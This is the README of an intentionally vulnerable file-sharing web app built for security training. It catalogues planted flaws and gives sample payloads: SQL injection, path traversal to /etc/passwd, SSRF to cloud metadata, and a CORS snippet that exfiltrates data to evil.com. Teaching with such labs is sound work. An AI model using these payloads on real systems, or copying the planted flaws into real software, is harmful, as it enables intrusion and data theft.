![Vulnerable Web App Logo](attached_assets/logomenu_1764376566200.png)

# Vulnerable File Sharing Platform

## SECURITY WARNING

**This application is INTENTIONALLY VULNERABLE and contains critical security flaws.**

**DO NOT:**
- Deploy this application to the internet
- Use real credentials or sensitive data
- Connect to production databases
- Run without network isolation

**THIS IS FOR EDUCATIONAL PURPOSES ONLY**

---

## Table of Contents

1. [Overview](#overview)
2. [Architecture Deep Dive](#architecture-deep-dive)
3. [Database Schema](#database-schema)
4. [API Reference](#api-reference)
5. [Vulnerability Catalog](#vulnerability-catalog)
6. [Exploitation Guides](#exploitation-guides)
7. [Tools Setup](#tools-setup)
8. [Remediation Guide](#remediation-guide)
9. [Challenge Scenarios](#challenge-scenarios)

---

## Overview

### Purpose

This platform simulates a real-world file-sharing application with intentionally embedded security vulnerabilities. It is designed for:

- **Cybersecurity students** learning penetration testing
- **Developers** understanding secure coding practices
- **Security researchers** practicing exploitation techniques
- **CTF enthusiasts** looking for practice targets

### Technology Stack

| Component | Technology | Version |
|-----------|------------|---------|
| Backend Framework | FastAPI | 0.100+ |
| Database | PostgreSQL/SQLite | 15+ |
| ORM | SQLAlchemy | 2.0+ |
| Template Engine | Jinja2 | 3.1+ |
| Frontend CSS | Bootstrap | 5.3 |
| Authentication | PyJWT | 2.8+ |
| ASGI Server | Uvicorn | 0.23+ |

### Default Credentials

| Account | Username | Password | Role |
|---------|----------|----------|------|
| Administrator | admin | admin123 | Admin |
| Test User | testuser | password | User |

**MD5 Hashes:**
- `admin123` → `0192023a7bbd73250516f069df18b500`
- `password` → `5f4dcc3b5aa765d61d8327deb882cf99`

---

## Architecture Deep Dive

### System Architecture Diagram

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                              CLIENT BROWSER                                  │
│  ┌─────────────────────────────────────────────────────────────────────────┐│
│  │  localStorage: { token: "eyJ...", user: {...} }                        ││
│  │  Exposed: API_KEY, API_SECRET in static/js/app.js                      ││
│  │  Hidden Admin Panel: Only visible to authenticated admins              ││
│  └─────────────────────────────────────────────────────────────────────────┘│
└─────────────────────────────────────────────────────────────────────────────┘
                                      │
                                      ▼ HTTP/HTTPS
┌─────────────────────────────────────────────────────────────────────────────┐
│                           FASTAPI APPLICATION                                │
│  ┌──────────────────┐  ┌──────────────────┐  ┌──────────────────┐          │
│  │   main.py        │  │  Jinja2 Templates │  │  Static Files    │          │
│  │   Entry Point    │  │  Server-side      │  │  CSS, JS         │          │
│  │   Route Config   │  │  Rendering        │  │  (Exposed Keys)  │          │
│  └──────────────────┘  └──────────────────┘  └──────────────────┘          │
│                                                                              │
│  ┌─────────────────────────────────────────────────────────────────────────┐│
│  │                         API ROUTERS                                      ││
│  │  ┌────────────┐ ┌────────────┐ ┌────────────┐ ┌────────────┐ ┌────────┐││
│  │  │ /api/auth  │ │ /api/files │ │/api/comments││ /api/admin │ │/api/   │││
│  │  │ register   │ │ upload     │ │ GET/POST   │ │ users      │ │search  │││
│  │  │ login      │ │ download   │ │ share      │ │ elevate    │ │ ?query │││
│  │  │ api-token  │ │ history    │ │ {file_id}  │ │ audit-logs │ │advanced│││
│  │  │ user-info  │ │ delete     │ │ (XSS vuln) │ │ (hidden)   │ │ (SQLi) │││
│  │  │ (MD5 hash) │ │ (traversal)│ │            │ │            │ │        │││
│  │  │ (weak JWT) │ │ (IDOR)     │ │            │ │            │ │        │││
│  │  └────────────┘ └────────────┘ └────────────┘ └────────────┘ └────────┘││
│  └─────────────────────────────────────────────────────────────────────────┘│
└─────────────────────────────────────────────────────────────────────────────┘
                                      │
                                      ▼ SQLAlchemy
┌─────────────────────────────────────────────────────────────────────────────┐
│                           DATABASE (PostgreSQL/SQLite)                       │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐    │
│  │    users     │  │    files     │  │   sessions   │  │  api_tokens  │    │
│  │  - id        │  │  - id        │  │  - id        │  │  - id        │    │
│  │  - username  │  │  - filename  │  │  - user_id   │  │  - user_id   │    │
│  │  - password  │  │  - filepath  │  │  - token     │  │  - token     │    │
│  │  - email     │  │  - is_public │  │  - ip_addr   │  │  - perms     │    │
│  │  - is_admin  │  │  - owner_id  │  │  - expires   │  │  - is_active │    │
│  │  - role      │  │  - version   │  │              │  │              │    │
│  └──────────────┘  └──────────────┘  └──────────────┘  └──────────────┘    │
│                                                                              │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐    │
│  │  comments    │  │ file_shares  │  │file_versions │  │  audit_logs  │    │
│  │  - id        │  │  - id        │  │  - id        │  │  - id        │    │
│  │  - content   │  │  - file_id   │  │  - file_id   │  │  - action    │    │
│  │  - file_id   │  │  - user_id   │  │  - version   │  │  - user_id   │    │
│  │  - author_id │  │  - share_tok │  │  - filepath  │  │  - details   │    │
│  │  - reply_to  │  │  - permission│  │  - created   │  │  - severity  │    │
│  └──────────────┘  └──────────────┘  └──────────────┘  └──────────────┘    │
└─────────────────────────────────────────────────────────────────────────────┘
                                      │
                                      ▼ File System
┌─────────────────────────────────────────────────────────────────────────────┐
│                           FILE STORAGE                                       │
│                         uploads/ directory                                   │
│                    (No type validation, no size limits)                      │
└─────────────────────────────────────────────────────────────────────────────┘
```

### Directory Structure

```
vulnerable-file-sharing/
│
├── main.py                          # Application entry point
│   ├── Registers all routers, configures static files and templates
│   └── CORS configured to allow all origins (VULNERABLE)
│
├── backend/
│   ├── api/
│   │   ├── auth.py                  # Authentication endpoints
│   │   │   ├── POST /api/auth/register
│   │   │   ├── POST /api/auth/login
│   │   │   ├── POST /api/auth/api-token/create
│   │   │   ├── GET /api/auth/api-token/list
│   │   │   ├── GET /api/auth/user-info/{id}
│   │   │   ├── POST /api/auth/forgot-password   # Rate limit bypass (VULNERABLE)
│   │   │   ├── POST /api/auth/reset-password    # No token validation (VULNERABLE)
│   │   │   ├── hash_password()      # Uses MD5 (VULNERABLE)
│   │   │   ├── create_token()       # Supports "none" algorithm (VULNERABLE)
│   │   │   └── verify_token()       # No signature verification (VULNERABLE)
│   │   │
│   │   ├── files.py                 # File management endpoints
│   │   │   ├── POST /api/files/upload
│   │   │   ├── GET /api/files/{id}              # IDOR (VULNERABLE)
│   │   │   ├── GET /api/files/{id}/info
│   │   │   ├── PUT /api/files/{id}/update
│   │   │   ├── DELETE /api/files/{id}
│   │   │   ├── POST /api/files/{id}/share
│   │   │   ├── GET /api/files/{id}/history
│   │   │   ├── GET /api/files/download/path     # Path traversal (VULNERABLE)
│   │   │   └── POST /api/files/fetch-from-url   # SSRF (VULNERABLE)
│   │   │
│   │   ├── comments.py              # Comment system endpoints
│   │   │   ├── GET /api/comments/{file_id}
│   │   │   └── POST /api/comments/{file_id}     # XSS possible (VULNERABLE)
│   │   │
│   │   ├── admin.py                 # Admin panel endpoints (HIDDEN)
│   │   │   ├── GET /api/admin/users             # No auth check (VULNERABLE)
│   │   │   ├── GET /api/admin/users/{id}/files  # IDOR (VULNERABLE)
│   │   │   ├── POST /api/admin/elevate/{id}     # No auth check (VULNERABLE)
│   │   │   ├── POST /api/admin/demote/{id}
│   │   │   ├── POST /api/admin/disable/{id}
│   │   │   ├── GET /api/admin/audit-logs        # Info disclosure (VULNERABLE)
│   │   │   ├── DELETE /api/admin/file/{id}
│   │   │   └── GET /api/admin/stats
│   │   │
│   │   └── search.py                # Search functionality
│   │       ├── GET /api/search/?query=          # SQL injection (VULNERABLE)
│   │       ├── GET /api/search/advanced         # ORDER BY injection (VULNERABLE)
│   │       └── GET /api/search/by-hash          # Hash enumeration (VULNERABLE)
│   │
│   ├── database/
│   │   └── config.py                # Database configuration (SQLite fallback)
│   │
│   ├── models/
│   │   └── models.py                # SQLAlchemy ORM models
│   │       ├── User, Session, APIToken
│   │       ├── File, FileVersion, FileShare
│   │       ├── Comment, AuditLog
│   │
│   └── utils/
│       ├── auth_utils.py            # Centralized authentication helper
│       └── logging.py               # Security event logging
│
├── templates/
│   ├── components/
│   │   ├── header.html              # Navigation (Admin hidden by default)
│   │   └── footer.html              # Footer, includes app.js
│   │
│   └── pages/
│       ├── home.html                # Landing page
│       ├── login.html               # Login form
│       ├── register.html            # Registration form
│       ├── upload.html              # File upload form
│       ├── files.html               # File listing page
│       ├── file_detail.html         # Single file view with comments (XSS)
│       ├── admin.html               # Admin panel UI (discoverable)
│       └── search.html              # Search interface
│
├── static/
│   ├── css/
│   │   └── style.css                # Custom styles
│   │
│   └── js/
│       └── app.js                   # Contains EXPOSED secrets (VULNERABLE)
│           ├── API_KEY = "hardcoded_api_key_abc123"
│           ├── API_SECRET = "super_secret_key_12345"
│           └── Admin panel visibility logic (client-side bypass possible)
│
├── uploads/                         # File storage directory
│
├── seed_data.py                     # Database seeding script
│
└── README.md                        # This documentation
```

---

## Database Schema

### Entity Relationship Diagram

```
┌──────────────────┐       ┌──────────────────┐       ┌──────────────────┐
│      USERS       │       │      FILES       │       │    COMMENTS      │
├──────────────────┤       ├──────────────────┤       ├──────────────────┤
│ id (PK)          │───┐   │ id (PK)          │───┐   │ id (PK)          │
│ username (UNIQUE)│   │   │ filename         │   │   │ content          │
│ password (MD5)   │   │   │ filepath         │   │   │ created_at       │
│ email            │   │   │ is_public        │   │   │ edited_at        │
│ is_admin         │   └──▶│ owner_id (FK)    │   └──▶│ file_id (FK)     │
│ role             │       │ uploaded_at      │       │ author_id (FK)   │
│ is_active        │       │ description      │       │ reply_to (FK)    │
│ bio              │       │ file_size        │       │ is_deleted       │
│ last_login       │       │ content_hash     │       └──────────────────┘
│ created_at       │       │ download_count   │
└──────────────────┘       │ version          │
        │                  │ is_deleted       │
        │                  └──────────────────┘
        │                          │
        ▼                          ▼
┌──────────────────┐       ┌──────────────────┐       ┌──────────────────┐
│    SESSIONS      │       │   FILE_SHARES    │       │  FILE_VERSIONS   │
├──────────────────┤       ├──────────────────┤       ├──────────────────┤
│ id (PK)          │       │ id (PK)          │       │ id (PK)          │
│ user_id (FK)     │       │ file_id (FK)     │       │ file_id (FK)     │
│ session_token    │       │ shared_with (FK) │       │ version_number   │
│ ip_address       │       │ permission       │       │ filepath         │
│ user_agent       │       │ share_token      │       │ created_at       │
│ created_at       │       │ shared_at        │       │ created_by (FK)  │
│ expires_at       │       │ expires_at       │       └──────────────────┘
│ is_active        │       └──────────────────┘
└──────────────────┘
        │
        ▼
┌──────────────────┐       ┌──────────────────┐
│   API_TOKENS     │       │   AUDIT_LOGS     │
├──────────────────┤       ├──────────────────┤
│ id (PK)          │       │ id (PK)          │
│ user_id (FK)     │       │ action           │
│ token            │       │ user_id (FK)     │
│ name             │       │ details          │
│ created_at       │       │ severity         │
│ last_used        │       │ timestamp        │
│ is_active        │       │ ip_address       │
│ permissions      │       │ endpoint         │
└──────────────────┘       └──────────────────┘
```

---

## API Reference

### Authentication Endpoints

#### POST /api/auth/register

**Description:** Register a new user account.

**Request:**
```bash
curl -X POST http://localhost:5000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{
    "username": "newuser",
    "password": "mypassword",
    "email": "user@example.com"
  }'
```

**Response (200 OK):**
```json
{
  "message": "User registered successfully",
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "user": {
    "id": 3,
    "username": "newuser",
    "email": "user@example.com",
    "is_admin": false
  }
}
```

**Vulnerabilities:**
- Information disclosure: reveals if username already exists
- No input validation, accepts any password length
- Email exposed in response

---

#### POST /api/auth/login

**Description:** Authenticate a user and receive a JWT token.

**Response includes:**
- JWT token
- Session token (weak generation)
- User details including role

**Vulnerabilities:**
- User enumeration via different error messages
- MD5 password hashing
- Weak session token generation

---

#### POST /api/auth/api-token/create

**Description:** Create a personal API token for programmatic access.

**Vulnerability:** Weak token generation (predictable), tokens exposed in list endpoint.

---

#### GET /api/auth/user-info/{user_id}

**Description:** Get user information by ID.

**Vulnerability:** User enumeration and information disclosure - exposes email, role, bio, file count.

---

### File Endpoints

#### GET /api/files/{file_id}

**Description:** Download a file by ID.

**Vulnerability:** IDOR - No ownership check. Any user can download any file (public or private) by guessing the file ID.

---

#### GET /api/files/download/path

**Description:** Download a file by filesystem path.

**Request:**
```bash
curl "http://localhost:5000/api/files/download/path?path=/etc/passwd"
```

**Vulnerability:** Path traversal - can read any file on the filesystem.

---

#### POST /api/files/{file_id}/share

**Description:** Share a file with another user.

**Response includes share_token for direct access.**

**Vulnerability:** Weak share token generation.

---

#### POST /api/files/fetch-from-url

**Description:** Fetch a file from an external URL. Intended for importing remote files.

**Request:**
```bash
curl -X POST "http://localhost:5000/api/files/fetch-from-url?url=http://internal-service:8080/admin" \
  -H "Authorization: Bearer <token>"
```

**Vulnerability:** SSRF (Server-Side Request Forgery) - No URL validation allows access to internal services, cloud metadata endpoints (169.254.169.254), and internal network resources.

**Attack Examples:**
- Access AWS metadata: `?url=http://169.254.169.254/latest/meta-data/`
- Scan internal ports: `?url=http://localhost:6379/` (Redis)
- Access internal APIs: `?url=http://internal-api:8080/admin`

---

#### POST /api/auth/forgot-password

**Description:** Request a password reset link.

**Request:**
```bash
curl -X POST "http://localhost:5000/api/auth/forgot-password?username=admin"
```

**Response (User Exists):**
```json
{
  "message": "Password reset link sent to email associated with 'admin'",
  "reset_token": "a1b2c3d4e5f6...",
  "email_hint": "adm***@example.com"
}
```

**Response (User Not Found):**
```json
{
  "message": "If user 'nonexistent' exists, a reset link will be sent",
  "reset_token": null
}
```

**Vulnerability:** Rate Limiting Bypass - No throttling allows:
- Username enumeration (different responses for valid/invalid users)
- Brute force attacks on usernames
- Account harvesting at scale

---

### CORS Configuration (main.py)

**Description:** Cross-Origin Resource Sharing is configured to allow requests from any origin.

**Vulnerability:** CORS Misconfiguration - The application accepts requests from any domain with credentials:
```python
allow_origins=["*"]
allow_credentials=True
```

**Attack Scenario:**
A malicious website can make authenticated requests to the API and steal user data:
```javascript
// On attacker's website
fetch('http://vulnerable-app.com/api/auth/user-info/1', {
  credentials: 'include'
}).then(r => r.json()).then(data => {
  // Send stolen data to attacker
  fetch('http://evil.com/steal?data=' + JSON.stringify(data));
});
```

---

### Admin Endpoints (Hidden)

The admin panel is not visible in the navigation by default. Pentesters must discover it through:
- Directory enumeration
- HTML source inspection
- JavaScript analysis
- API endpoint fuzzing

#### GET /api/admin/users

**Vulnerability:** No admin check - any authenticated user can access all user data.

#### POST /api/admin/elevate/{user_id}

**Vulnerability:** No admin check - any authenticated user can elevate themselves to admin.

#### GET /api/admin/audit-logs

**Vulnerability:** Exposes security logs including SQL injection attempts, login history.

---

### Search Endpoints

#### GET /api/search/?query=

**Vulnerability:** SQL injection - query is concatenated directly into SQL.

**Exploitation:**
```bash
curl "http://localhost:5000/api/search/?query=' UNION SELECT id, username, password, email FROM users--"
```

#### GET /api/search/advanced

**Vulnerability:** ORDER BY injection via the `order` parameter.

#### GET /api/search/by-hash

**Vulnerability:** File enumeration by content hash - can discover duplicate files.

---

## Vulnerability Catalog

### Summary Table

| ID | Vulnerability | OWASP Category | Severity | Location |
|----|---------------|----------------|----------|----------|
| V01 | SQL Injection | A03:2021 Injection | CRITICAL | /api/search |
| V02 | ORDER BY Injection | A03:2021 Injection | HIGH | /api/search/advanced |
| V03 | Weak Password Hashing (MD5) | A02:2021 Crypto | HIGH | auth.py |
| V04 | JWT None Algorithm | A07:2021 Auth | CRITICAL | auth.py |
| V05 | JWT No Signature Verification | A07:2021 Auth | CRITICAL | auth.py |
| V06 | Hardcoded Secrets | A02:2021 Crypto | HIGH | auth.py, app.js |
| V07 | Weak Session Tokens | A07:2021 Auth | MEDIUM | auth.py |
| V08 | Weak API Tokens | A07:2021 Auth | MEDIUM | auth.py |
| V09 | No Token Expiration | A07:2021 Auth | MEDIUM | auth.py |
| V10 | IDOR File Access | A01:2021 Access | HIGH | files.py |
| V11 | IDOR File Delete | A01:2021 Access | HIGH | files.py |
| V12 | Path Traversal | A01:2021 Access | CRITICAL | files.py |
| V13 | Unrestricted File Upload | A04:2021 Design | HIGH | files.py |
| V14 | Stored XSS | A03:2021 Injection | HIGH | comments.py |
| V15 | Broken Admin Access | A01:2021 Access | CRITICAL | admin.py (hidden) |
| V16 | Privilege Escalation | A01:2021 Access | CRITICAL | admin.py |
| V17 | User Enumeration | A07:2021 Auth | MEDIUM | auth.py |
| V18 | Information Disclosure | A01:2021 Access | MEDIUM | Multiple |
| V19 | Audit Log Exposure | A01:2021 Access | HIGH | admin.py |
| V20 | Missing CSRF Protection | A01:2021 Access | MEDIUM | All endpoints |
| V21 | Rate Limiting Bypass | A04:2021 Design | HIGH | auth.py |
| V22 | Sensitive Data in Frontend | A02:2021 Crypto | HIGH | app.js |
| V23 | Client-side Auth Bypass | A07:2021 Auth | MEDIUM | app.js |
| V24 | Hash-based File Enumeration | A01:2021 Access | LOW | search.py |
| V25 | CORS Misconfiguration | A05:2021 Misconfig | HIGH | main.py |
| V26 | SSRF (Server-Side Request Forgery) | A10:2021 SSRF | CRITICAL | files.py |

---

## Challenge Scenarios

### Beginner Track (1-2 hours)

1. **Find Hidden Admin Panel**
   - Discover the admin endpoint through source inspection or fuzzing
   - Access admin functionality without authentication

2. **SQL Injection**
   - Extract user credentials from the database
   - Crack MD5 password hashes

3. **IDOR Exploitation**
   - Access other users' private files
   - Download files without authorization

### Intermediate Track (2-3 hours)

1. **JWT Token Manipulation**
   - Forge admin tokens using the "none" algorithm
   - Exploit signature verification bypass

2. **Privilege Escalation**
   - Escalate a regular user to admin
   - Modify localStorage to reveal admin panel

3. **Path Traversal**
   - Read sensitive system files
   - Access application configuration

### Advanced Track (3-4 hours)

1. **Complete Attack Chain**
   - SQL injection → Credential extraction
   - Password cracking → Account takeover
   - Privilege escalation → Admin access
   - Path traversal → System compromise

2. **Stored XSS Campaign**
   - Plant XSS payloads in comments
   - Steal session tokens
   - Create persistent backdoor

3. **API Token Abuse**
   - Enumerate API tokens
   - Exploit weak token generation
   - Bypass rate limiting

---

## Remediation Guide

For each vulnerability, the platform can be hardened for defensive training:

| Vulnerability | Fix |
|---------------|-----|
| SQL Injection | Use parameterized queries |
| MD5 Hashing | Switch to bcrypt/argon2 |
| JWT None Algorithm | Validate algorithm header |
| Hardcoded Secrets | Use environment variables |
| IDOR | Implement ownership checks |
| Path Traversal | Sanitize file paths |
| XSS | Sanitize user input, use CSP |
| Broken Access Control | Add role-based authorization |

---

## Legal Notice

This application is for **educational purposes only**.

**By using this application, you agree to:**
- Use it in isolated, controlled environments only
- Not deploy to production systems
- Follow all applicable laws and regulations
- Only test systems you have permission to test
- Use knowledge responsibly and ethically

**Unauthorized access to computer systems is illegal.**

---

*Happy learning! Master web application security through hands-on practice.* 
